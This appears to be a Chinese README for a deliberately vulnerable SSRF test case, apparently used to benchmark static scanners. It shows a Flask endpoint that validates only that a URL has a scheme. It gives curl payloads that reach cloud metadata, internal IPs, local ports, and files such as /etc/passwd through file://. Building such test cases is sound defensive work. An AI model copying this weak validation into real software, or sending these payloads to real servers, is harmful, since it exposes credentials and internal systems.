# SSRF Test Case 03 - urllib Basic (Scheme Check Only)

## 漏洞描述
本测试用例展示了使用 `urllib.request.urlopen()` 的 SSRF 漏洞。应用程序仅验证 URL 的 scheme 非空，允许访问任意内网地址，并支持 `file://` 协议直接读取服务器本地文件。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/content.py` - 处理内容预览请求
- **服务层**: `services/content.py` - 发起 HTTP 请求 **(SINK点)**
- **模型层**: `models/preview_log.py` - 请求日志
- **工具类**: `utils/url_checker.py` - URL 验证（仅 scheme 非空检查）

## 数据流
```
HTTP Request (url parameter)
    ↓
app.py:preview_content() [SOURCE]
    ↓
ContentController.fetch_preview() [PROPAGATION]
    ↓
UrlChecker.validate_url() [WEAK DEFENSE - 仅检查scheme非空]
    ↓
ContentService.fetch_content() [SINK - SSRF]
    ↓
urllib.request.urlopen(Request(url)) [OUTBOUND REQUEST]
```

## 漏洞点

### 弱 URL 验证 (`utils/url_checker.py:14-25`)

**问题代码**:
```python
parsed = urlparse(url)
if not parsed.scheme:
    return False, "Invalid URL: missing scheme"
# 没有检查 scheme 是否安全
# 没有阻止内网地址
```

**问题**:
- 仅检查 scheme 非空，不验证 scheme 是否合法（允许 `file://`, `ftp://` 等）
- 不检查目标是否为内网/私有地址

### urllib.request.urlopen SINK (`services/content.py:21-26`)

```python
req = Request(url)
with urllib.request.urlopen(req, timeout=self.timeout) as response:
    content = response.read(4096).decode('utf-8', errors='replace')
```

**额外攻击面**: `urllib.request.urlopen` 原生支持 `file://` 协议，可直接读取服务器本地任意文件。

## 攻击示例

```bash
# 访问云元数据服务
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/latest/meta-data/"}'

# 访问内网服务
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "http://192.168.1.1/"}'

# 扫描本地端口
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:6379/"}'

# file:// 协议读取本地文件
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "file:///etc/passwd"}'

# file:// 读取应用配置
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "file:///app/app.py"}'
```

## 测试方法
```bash
# 测试1: 正常外部URL
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "https://example.com"}'

# 测试2: file:// 协议读取本地文件
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "file:///etc/passwd"}'

# 测试3: 访问元数据服务
curl -X POST http://localhost:5012/api/content/preview \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/"}'
```

## 预期检测
静态扫描工具应该检测到:
- `urllib.request.urlopen()` 使用用户控制的 URL
- URL 验证仅检查 scheme 非空，未限制为安全 scheme
- 未阻止 `file://`, `ftp://` 等危险协议
- 未过滤内网 IP 地址（127.0.0.1, 169.254.x.x, 10.x.x.x 等）
